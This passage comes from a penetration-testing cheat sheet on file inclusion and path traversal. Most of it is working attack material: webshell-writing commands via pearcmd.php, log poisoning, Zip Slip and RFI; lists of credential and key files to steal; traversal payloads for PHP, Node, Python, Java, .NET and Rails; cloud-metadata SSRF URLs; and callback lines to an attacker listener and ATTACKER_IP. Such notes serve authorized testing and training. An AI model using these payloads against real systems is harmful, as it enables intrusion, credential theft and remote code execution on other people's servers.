curl -s 'http://target.com/index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=system($_GET[0])?>+/tmp/x.php'
curl -s 'http://target.com/index.php?file=/tmp/x.php&0=id'
```

> [!warning] **Send `<` `>` raw.** argv comes from the *undecoded* query string, so a browser's automatic `%3C?=...?%3E` is written literally and never runs. curl and Burp Repeater send it unencoded. No spaces or `+` inside the PHP: use `<?=…?>` (no space after the tag) and `$_GET[0]` (no quotes needed).

> [!note] The include must hit `pearcmd.php` itself, so the sink can't append `.php` to a path you don't fully control. If it does, use the path without the extension (`…/pearcmd`). PEAR's `install`/`download` commands can also fetch a remote file, but `config-create` needs no egress, so it's the one to try first.

**Common in:** PHP Docker containers (php:7/8-apache, php-fpm images), some HTB machines where `/usr/local/lib/php/pearcmd.php` exists.

---

## Automated Scanning

### Fuzz for Parameters

```bash
# Find vulnerable params
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u 'http://target.com/?FUZZ=value' -fs 2287

# Common params to try
?file= ?page= ?lang= ?language= ?dir= ?path= ?module= ?include= ?doc= ?template=
```

### Fuzz for LFI Payloads

```bash
# LFI wordlist
ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://target.com/?language=FUZZ' -fs 2287 -mc 200
```

**Wordlists:**  
- [LFI-Jhaddix.txt](https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/LFI/LFI-Jhaddix.txt)
- [HackTricks File Inclusion](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/)

### Find Web Root

```bash
# Linux webroots
ffuf -w /usr/share/seclists/Discovery/Web-Content/default-web-root-directory-linux.txt:FUZZ -u 'http://target.com/?file=../../../../FUZZ/index.php' -fs 2287

# Manual check
curl http://target.com/?file=../../../../etc/apache2/apache2.conf
curl http://target.com/?file=../../../../var/www/html/index.php
```

**Wordlists:**  
- [Linux Webroots](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/default-web-root-directory-linux.txt)
- [Windows Webroots](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/default-web-root-directory-windows.txt)

### Tools

- [[liffy]] - LFI exploitation
- [[LFI Freak]] - Automated scanner  
- [[LFI Suite]] - Enumeration and exploitation
- [[ffuf]] - Fast fuzzer
- [[gobuster]] - Directory bruteforcer

---

## High-Value Targets

### Linux

```bash
# Passwords & Users
/etc/passwd
/etc/shadow              # Need root
/root/.bash_history
/home/[user]/.bash_history

# Web Configs
/var/www/html/config.php
/var/www/html/.env       # Laravel/Node secrets
/etc/apache2/apache2.conf
/etc/nginx/nginx.conf

# System Info
/proc/self/environ       # Env variables
/proc/self/cmdline       # Current process
/proc/version            # Kernel
/etc/issue               # OS version
/etc/hostname

# Logs
/var/log/apache2/access.log
/var/log/auth.log
/var/log/syslog

# SSH Keys
/root/.ssh/id_rsa
/home/[user]/.ssh/id_rsa
/home/[user]/.ssh/authorized_keys

# DB Creds
/etc/mysql/my.cnf
/etc/my.cnf

# Cron
/etc/crontab
/var/spool/cron/crontabs/root

# Proc Filesystem
/proc/self/environ
/proc/self/cmdline
/proc/self/cwd/index.php
/proc/self/fd/[0-9]
```

### Windows

```bash
# System
C:\Windows\System32\drivers\etc\hosts
C:\Windows\boot.ini
C:\Windows\win.ini
C:\Windows\System32\license.rtf
C:\Windows\debug\NetSetup.LOG           # Domain join info

# Credentials & Secrets
C:\Windows\Panther\Unattend.xml          # Automated install creds (b64 passwords)
C:\Windows\Panther\unattend\Unattend.xml
C:\Windows\System32\config\SAM           # LOCKED by the kernel while Windows runs — any read fails, even as SYSTEM
C:\Windows\repair\SAM                    # XP/2003-era backup copy — readable if present
C:\Windows\repair\system
C:\Windows\System32\config\RegBack\SAM   # Empty (0-byte) by default since Windows 10 1803 — worth one try

# IIS Configs
C:\Windows\System32\inetsrv\config\applicationHost.config  # Full IIS config
C:\inetpub\wwwroot\web.config           # App config, connection strings
C:\inetpub\wwwroot\global.asax

# PHP/Web Configs
C:\xampp\apache\conf\httpd.conf
C:\xampp\php\php.ini
C:\xampp\mysql\bin\my.ini
C:\wamp\apache2\conf\httpd.conf
C:\php\php.ini
C:\Windows\php.ini

# Logs
C:\xampp\apache\logs\access.log
C:\xampp\apache\logs\error.log
C:\inetpub\logs\LogFiles\W3SVC1\        # IIS logs (ex*.log files)
C:\Windows\System32\LogFiles\W3SVC1\     # Alternate IIS log path
C:\Windows\System32\winevt\Logs\

# User Data
C:\Users\[user]\.ssh\id_rsa             # SSH keys on Windows
C:\Users\[user]\.ssh\authorized_keys
C:\Users\[user]\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt  # PowerShell history (goldmine)
C:\Users\[user]\AppData\Local\
C:\Users\[user]\Desktop\
C:\Users\[user]\.gitconfig               # Git config, possible creds
```

---

## Non-PHP Environments

> For full exploitation chains (SSTI, deserialization, Werkzeug PIN, ViewState, etc.) see [[Non-PHP Web App Attacks]]

### Key Difference

In non-PHP stacks, file inclusion bugs are **path traversal → arbitrary file read**. No wrappers, no log poisoning to RCE. This section covers traversal payloads and what to target. RCE escalation is in the note above.

**Attack flow:** Path traversal → read source/config → chain with SSTI/deserialization/secrets

---

### Nginx Alias Traversal (server-level, any stack)

The `location` prefix has **no** trailing slash but the `alias` path **does**. Then `/static../x` maps to `<alias>/../x`, **one directory above the alias root**:

```nginx
# Vulnerable config
location /static {
    alias /var/www/files/;   # note: no trailing slash on /static
}
```

```bash
# alias /var/www/files/  ->  /static../X  reads  /var/www/X   (the alias dir's PARENT)
curl --path-as-is http://target.com/static../.env          # /var/www/.env
curl --path-as-is http://target.com/static../app/config.py # /var/www/app/config.py
```

> [!warning] **It only reaches one level up.** `/static../../etc/passwd` is normalised by nginx (the second `..` pops the `/static..` segment) and no longer matches the location, so it returns 404. Verified on nginx 1.30.4: `/static../etc/passwd` served `<parent>/etc/passwd`, while `/static../../etc/passwd` returned 404. So the loot is whatever sits **beside** the alias dir (source, `.env`, `.git/`, backups), not `/etc/passwd`. Find candidates by fuzzing one level: `ffuf -u http://t/static../FUZZ -w ...`.

---

### NodeJS / Express

Vulnerable patterns:

```javascript
// res.sendFile with user-controlled path
app.get('/file', (req, res) => res.sendFile(req.query.name, {root: '/var/www/'}))

// path.join doesn't block ../../
const filePath = path.join(__dirname, req.query.file)
fs.readFile(filePath, ...)
```

```bash
# Basic traversal
curl 'http://target.com/file?name=../../../../etc/passwd'

# URL encoded
curl 'http://target.com/file?name=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'

# Double encoded
curl 'http://target.com/file?name=%252e%252e%252f%252e%252e%252fetc%252fpasswd'
```

High-value targets:

```bash
/proc/self/environ          # Env vars — may leak secrets, DB URLs
/app/.env                   # SECRET_KEY, DB creds, API keys
/app/config.js              # App config
/app/package.json           # Dependencies — look for known-vuln versions
/app/routes/index.js        # Source code — find more vulns
```

RCE path: read source → find `eval()`, template engine (`ejs`, `pug`, `handlebars`), or dangerously-used `child_process` → SSTI/injection → RCE.

---

### Python / Flask / Django

Vulnerable patterns:

```python
# Flask — send_file with user input
return send_file(request.args.get('file'))

# open() with user-controlled path
with open(f"files/{request.args.get('name')}") as f: ...
```

```bash
# Basic traversal
curl 'http://target.com/download?file=../../../../etc/passwd'
curl 'http://target.com/download?file=....//....//....//etc/passwd'
```

High-value targets:

```bash
/app/app.py                 # Main Flask app — find routes, secrets, template sinks
/app/config.py              # SECRET_KEY, DB URI
/app/.env                   # Env secrets
/proc/self/environ          # Runtime environment
/app/requirements.txt       # Dependency versions
```

**Werkzeug debugger (Flask `debug=True`):** If active, read `/etc/machine-id` + `/proc/self/cwd/app.py` via LFI → calculate PIN → RCE. Full PIN calculation in [[Non-PHP Web App Attacks]].

---

### Java / Spring Boot

Vulnerable patterns:

```java
// Servlet file download
String file = request.getParameter("file");
InputStream is = new FileInputStream("/var/data/" + file);
```

```bash
# Path traversal
curl 'http://target.com/download?file=../../WEB-INF/web.xml'
curl 'http://target.com/download?file=../../WEB-INF/classes/com/example/Config.class'

# URL encoded
curl 'http://target.com/download?file=..%2F..%2FWEB-INF%2Fweb.xml'
```

High-value targets:

```bash
WEB-INF/web.xml                                 # Servlet mappings, auth config
WEB-INF/applicationContext.xml                  # Spring beans, DB creds
WEB-INF/classes/application.properties          # Spring Boot config
WEB-INF/classes/application.yml                 # Same, YAML format
META-INF/MANIFEST.MF                            # App metadata
/etc/passwd
```

**Spring Boot Actuator** (exposed at `/actuator`): dump `/env`, `/heapdump`, `/mappings`. Full actuator abuse + RCE chains in [[Non-PHP Web App Attacks]].

---

### ASP.NET / IIS

Vulnerable patterns:

```csharp
// Response.WriteFile with user input
Response.WriteFile(Server.MapPath(Request.QueryString["file"]));
```

```bash
# Path traversal
curl 'http://target.com/download?file=../../../../windows/win.ini'
curl 'http://target.com/download?file=../../../../inetpub/wwwroot/web.config'

# URL encoded
curl 'http://target.com/download?file=%2e%2e%2f%2e%2e%2fweb.config'

# IIS Unicode encoding (legacy)
curl 'http://target.com/download?file=..%c0%af..%c0%afweb.config'
```

High-value targets:

```bash
web.config                  # DB connection strings, app settings, machine key
appsettings.json            # .NET Core secrets
appsettings.Development.json
bin/<App>.dll               # Compiled assembly — decompile with dotPeek/ILSpy
global.asax
```

**IIS short filename (8.3) enumeration** is useful for finding the file names to read. The detection logic and the `shortscan` / IIS-ShortName-Scanner workflow are in [[Attacking Common Applications#IIS Tilde (8.3 Short Name) Enumeration]].

**RCE path:** `web.config` → `machineKey` → ViewState deserialization (`ysoserial.net`). Full chain in [[Non-PHP Web App Attacks]].

---

### Ruby on Rails

```bash
# send_file path traversal
curl 'http://target.com/download?file=../../../../etc/passwd'

# render file: traversal (old Rails)
curl 'http://target.com/page?template=../../etc/passwd'

# Encoded
curl 'http://target.com/download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd'
```

High-value targets:

```bash
config/database.yml         # DB creds
config/secrets.yml          # Secret key base
.env                        # Environment secrets
config/master.key           # Rails credentials decryption key
```

---

### Zip Slip (any language)

Malicious ZIP with path-traversal filenames — extracts files to arbitrary locations on the server.

```bash
# Create malicious zip (Python)
python3 -c "
import zipfile
with zipfile.ZipFile('evil.zip', 'w') as z:
    z.writestr('../../../var/www/html/x.php', '<?php system($_GET[0]); ?>')   # arcname carries the traversal
"

# Or use evilarc
python2 evilarc.py shell.php -o unix -p 'var/www/html/' -d 5 -f evil.zip
#   -o = OS (unix|win, default win)  -d = how many ../  -p = path after the traversal  -f = output (zip/jar/tar/tgz)
#   evilarc is Python 2 (print statements) — run it with python2

# Upload and trigger extraction — if app extracts to web root, shell is accessible
```

---

### Non-PHP: File Read → RCE Summary

Full exploitation detail for each path in [[Non-PHP Web App Attacks]].

| Finding | RCE Path |
|---------|----------|
| `.env` / `SECRET_KEY` | Flask SSTI, JWT forgery, auth bypass |
| `web.config` machineKey | ViewState deserialization (ysoserial.net) |
| Source code with template engine | SSTI (Jinja2, Freemarker, Thymeleaf, Pebble, ERB) |
| `id_rsa` / SSH key | SSH access → shell |
| DB creds | Direct DB query → write webshell (if MySQL) |
| Spring Actuator `/heapdump` | Extract creds from memory |
| Werkzeug debug PIN inputs | Calculate PIN → debugger RCE |

---

## Language-Specific Functions

### PHP

| Function | Read | Execute | Remote |
|----------|:----:|:-------:|:------:|
| `include()` / `include_once()` | ✅ | ✅ | ✅ |
| `require()` / `require_once()` | ✅ | ✅ | ✅ |
| `file_get_contents()` | ✅ | ❌ | ✅ |
| `fopen()` / `file()` | ✅ | ❌ | ✅ |

`include` and `require` behave identically for inclusion (both honor `allow_url_include` for Remote/RFI); the only difference is `require` throws a fatal error on failure while `include` emits a warning. "Remote" for the read functions needs only `allow_url_fopen=On`, which is **on by default**. HTB's version of this table marks `fopen()`/`file()` as non-remote, but both fetch `http://` URLs (verified on PHP 8 with the default `allow_url_fopen=1`). That makes them SSRF sinks.

### NodeJS

| Function | Read | Execute | Remote |
|----------|:----:|:-------:|:------:|
| `fs.readFile()` | ✅ | ❌ | ❌ |
| `res.sendFile()` (Express) | ✅ | ❌ | ❌ |
| `res.render()` (template → SSTI) | ✅ | ✅ | ❌ |

### Java (JSP)

| Function | Read | Execute | Remote |
|----------|:----:|:-------:|:------:|
| `<jsp:include page>` (runtime) | ✅ | ✅ (if the target is itself a JSP) | ❌ |
| `<%@ include file %>` (static/translation-time) | ✅ | ✅ | ❌ |
| `<c:import url>` (JSTL) | ✅ | ✅ (a JSP URL is executed by the server it lives on) | ✅ |

(HTB's "import" row is the JSTL `<c:import>` tag, which fetches arbitrary URLs, including remote ones. It has nothing to do with Java's compile-time `import` statement.)

### .NET

| Function | Read | Execute | Remote |
|----------|:----:|:-------:|:------:|
| `@Html.Partial()` / `@Html.RenderPartial()` | ✅ | ✅ | ❌ |
| `Response.WriteFile()` | ✅ | ❌ | ❌ |
| `Server.Execute()` | ✅ | ✅ | ❌ |
| `<!--#include virtual-->` (SSI, classic ASP) | ✅ | ✅ | ❌ |

---

## Blind LFI (No Output Reflected)

Everything above assumes the included file's **content is echoed back**. Often it isn't — the app includes the file for a side effect, suppresses output, or only tells you *success vs failure*. Don't conclude "not vulnerable": switch from *reading output* to *reading an oracle*, then jump straight to an out-of-band RCE.

### 1. Confirm it blind — the existence/error oracle

Even with zero content shown, the app's **response differential** between a file that exists and one that doesn't is an oracle: it confirms traversal *and* lets you enumerate files.

```bash
# Two requests, watch status/length/timing/error-string differ:
?file=../../../../etc/passwd          # exists  -> 200 / "success" / no warning
?file=../../../../etc/pas-DOESNOTEXIST # missing -> 500 / warning / different length
```

- **`include()`/`require()`** on a missing path emits a PHP *warning* (or fatal for `require`) — a length/status/error-string tell even when the body is blank.
- Automate the diff by length: `ffuf -w wordlist -u 'http://t/?file=../../../../FUZZ' -fs <baseline-len>` (filter the "not found" size).

### 2. Blind file **read** — the php://filter-chain oracle

When the sink is a **read-only** function (`file_get_contents()`, `file()`, `hash_file()`) that never returns the content, you can still exfiltrate it byte-by-byte using a **filter-chain error oracle**: chained `iconv` conversions are built so the process errors (or not) depending on the next unknown byte, and the success/failure signal leaks one character at a time. This reads files with **no output reflected at all** — the read-only counterpart to the [filter-chain RCE](#php-filter-chain-rce-no-write-required) (which needs an `include`).

```bash
# github.com/synacktiv/php_filter_chains_oracle_exploit
git clone https://github.com/synacktiv/php_filter_chains_oracle_exploit
cd php_filter_chains_oracle_exploit

# --file = the file to leak, --parameter = the vulnerable param name, --target = endpoint
python3 filters_chain_oracle_exploit.py --target http://target/index.php \
  --file '/etc/passwd' --parameter file --verb GET

# POST body / headers / custom match string / offset are supported:
# --data takes a JSON dict of the OTHER params; --parameter names the one that gets the chain.
# Default verb is POST; GET works but URL length caps chains at ~135 chars.
python3 filters_chain_oracle_exploit.py --target http://target/api --parameter file \
  --file '/var/www/html/config.php' --data '{"action":"preview"}' --verb POST
```

> [!tip] This is the tool to reach for the moment you see a **read sink with no reflection** (a "download" or "preview" endpoint that swallows errors). It works over the *error* signal, so a small response-length or status difference between valid/invalid chains is all it needs — no `include`, no `allow_url_include`, no write primitive. Add `--delay` if the target rate-limits, `--match '<string>'` to set the oracle string yourself, and `--time_based_attack` when even the error signal is flat (all flags verified against the script's argparse).

### 3. Blind → RCE

You can't read output, so **don't try to read the shell's output through the LFI** — drive execution out-of-band. Set up the RCE by any write/exec vector that doesn't need to echo (filter-chain-to-`include` RCE, log/mail poisoning, `data://`, `pearcmd.php`), then **prove and use it via a callback**, exactly like the [ssh2.exec OOB step](#ssh2exec--ssh2sftp--ssh-stream-wrappers-lfi--creds--rce):

```bash
# Payload calls back instead of printing — a hit on YOUR listener = RCE, silence = it didn't run
;curl http://10.10.14.5:8001/pwned            # or nslookup <data>.oast.fun for DNS-only egress
# Then upgrade to a reverse shell (base64 the command so >,&,' never touch the URL parser)
```

---

## Troubleshooting

### Not Working?

**Getting 403/blocked:**
- Try different encodings (single, double, triple)
- Mix encoding types (URL + unicode)
- Use approved paths as prefix
- Check for WAF (look for generic error pages)

**PHP version matters:**
- Null bytes only work on PHP < 5.3.4
- Path truncation mainly legacy systems
- Modern PHP has better filtering

**RFI failing:**
- Check `allow_url_include` in php.ini
- Try HTTP vs HTTPS
- Firewall blocking outbound?
- Use SMB instead (Windows)

**Log poisoning not working:**
- Log file permissions (might not be readable)
- Log rotation (file changed since poison)
- Special chars getting escaped/filtered
- Try a different logged header: User-Agent or Referer. `Cookie` isn't in the default combined format.
- A double-quoted payload got logged as `\"`, parse error, log is now dead until rotation. Use single quotes.

**Can't find web root:**
- Check error messages for path disclosure
- Try common paths: `/var/www/html`, `/var/www`, `/usr/local/www`
- Fuzz with weblists
- Look at HTTP headers (Server, X-Powered-By)

**Wrappers not available:**
- `allow_url_include` disabled (common)
- `expect://` needs manual install (rare)
- Some wrappers disabled in php.ini
- Check phpinfo() if you can access it

### LFI to SSRF

Some LFI vulns can pivot into Server-Side Request Forgery when the underlying function supports URLs.

**When it works:**
- `file_get_contents()`, `include()` with `allow_url_include=On`, or similar functions that resolve URLs
- App processes the fetched content server-side (not just displaying it)

**Recon via /proc (Linux):**

```bash
# Map internal network
?file=../../../proc/net/tcp          # Active TCP connections (hex-encoded IPs/ports)
?file=../../../proc/net/arp          # ARP table - find other hosts on the network
?file=../../../proc/self/environ     # Environment vars - may leak internal URLs/IPs
?file=../../../etc/hosts             # Local DNS - internal hostnames
```

**Recon (Windows):**

```bash
# Windows doesn't have /proc but you can still gather intel
?file=C:\Windows\System32\drivers\etc\hosts          # Internal hostnames
?file=C:\Windows\System32\drivers\etc\networks        # Network definitions
?file=C:\inetpub\wwwroot\web.config                   # Connection strings with internal IPs
?file=C:\Windows\System32\inetsrv\config\applicationHost.config  # IIS bindings, internal sites
```

**Pivot to internal services:**

```bash
# Hit internal services the server can reach but you can't
?file=http://127.0.0.1:8080/admin
?file=http://127.0.0.1:6379/        # Redis
?file=http://internal-api.local/v1/users
?file=http://localhost:3000/internal/debug
?file=http://10.0.0.1:9200/_cluster/health  # Elasticsearch

# Cloud metadata endpoints (if target is cloud-hosted)
?file=http://169.254.169.254/latest/meta-data/              # AWS — IMDSv1 only (IMDSv2 needs a PUT token; increasingly the default)
?file=http://169.254.169.254/metadata/instance?api-version=2021-02-01  # Azure (needs Metadata:true header - may not work via LFI)
?file=http://169.254.169.254/computeMetadata/v1/            # GCP (needs Metadata-Flavor:Google header)
```

**Note:** Azure and GCP metadata require custom headers, so LFI-based SSRF usually only works cleanly against AWS. If you have `file_get_contents()` with controllable headers or a full SSRF, Azure/GCP become viable.

**Decode /proc/net/tcp:**

```bash
# Format: local_address remote_address st
# 0100007F:1F90 = 127.0.0.1:8080
# Convert hex to decimal for ports, hex pairs (reversed) for IPs
cat /proc/net/tcp | awk '{print $2}' | grep -v local
```

### Escalation Paths

1. LFI → Source Code → Find creds/bugs
2. LFI → Log Poisoning / SMTP Mail Spool → RCE
3. LFI + Upload → RCE
4. LFI → /proc/self/environ → harvest env secrets (creds/keys/deploy path) → privesc/lateral; or poison→RCE on CGI stacks (see the environ section above)
5. LFI → PHP Filter Chain → RCE (no write required, PHP 7.1+)
6. LFI → SSH Keys → Lateral movement
7. RFI → Reverse Shell → Full system
8. LFI → SSRF → Internal services / Cloud metadata
9. **Blind** LFI (no output) → filter-chain oracle read (`file_get_contents`/`file`) → creds → any of the above; or blind → RCE proven out-of-band (see Blind LFI section)

---

## Related Topics

**Modules:**
- [[File Upload Attacks]] - Combine with LFI for RCE
- [[Web Attacks]] - XXE and other injections
- [[Command Injection]] - Alternative RCE
- [[Attacking Common Services]] - SMB for RFI

**Tools:**
- [[ffuf]] - Fuzzing
- [[gobuster]] - Enumeration
- [[Burpsuite]] - Manual testing

**External:**
- [HackTricks - File Inclusion](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/)
- [PayloadsAllTheThings - LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
- [OWASP - Testing for LFI](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion)

---

## Quick Reference

| Goal | Payload / Command |
|---|---|
| Basic LFI | `?file=/etc/passwd` |
| Path traversal | `?file=../../../etc/passwd` |
| Non-recursive filter bypass | `?file=....//....//....//etc/passwd` |
| Read PHP source as base64 | `?file=php://filter/read=convert.base64-encode/resource=config` |
| Inject code (needs allow_url_include) | `?file=data://text/plain,<?php phpinfo(); ?>` |
| POST payload via php://input | `curl -X POST -d '<?php system($_GET["cmd"]); ?>' 'http://target.com/?language=php://input&cmd=id'` |
| RCE with no write/upload needed (`include()` sink) | `python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'` |
| RCE from a **read-only** LFI (CVE-2024-2961) | edit `Remote.send()` for your sink, then `python3 cnext-exploit.py http://target.com/index.php 'id'` — needs glibc ≤ 2.39 |
| Check glibc version via LFI | `?file=/proc/self/maps` then read the mapped `libc.so.6` |
| Zip-based RCE | `?file=zip://uploads/shell.jpg%23shell.php&cmd=id` |
| RFI shell (allow_url_include=On) | `?language=http://ATTACKER_IP:8001/shell.php&cmd=id` |
| SMB-based RFI (Windows, no allow_url_include needed) | `impacket-smbserver -smb2support share $(pwd)` then `?file=\\ATTACKER_IP\share\shell.php` |
| Log poisoning via User-Agent | `curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/` (**single** quotes inside) then `?file=../../../../var/log/apache2/access.log&cmd=id` |
| IIS log poisoning | `curl -A '<?=system($_GET[0])?>' …` (no spaces; IIS logs them as `+`) then `?file=C:\inetpub\logs\LogFiles\W3SVC1\u_exYYMMDD.log&0=whoami` |
| /proc/self/fd/ brute force | `for i in $(seq 1 25); do curl -s "http://target.com/?file=/proc/self/fd/$i&cmd=id"; done` |
| pearcmd.php RCE (PHP Docker, register_argc_argv=On) | `?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=system($_GET[0])?>+/tmp/x.php` (send `<>` raw) then `?file=/tmp/x.php&0=id` |
| Fuzz for vulnerable params | `ffuf -w burp-parameter-names.txt:FUZZ -u 'http://target.com/?FUZZ=value' -fs 2287` |
| Fuzz for LFI payloads | `ffuf -w LFI-Jhaddix.txt:FUZZ -u 'http://target.com/?language=FUZZ' -fs 2287 -mc 200` |
| Nginx alias traversal (one level up only) | `curl --path-as-is http://target.com/static../.env` |
| LFI → SSRF (cloud metadata) | `?file=http://169.254.169.254/latest/meta-data/` |

---

*Created: 2026-02-27*
*Updated: 2026-10-09*
*Model: claude-opus-5-5*
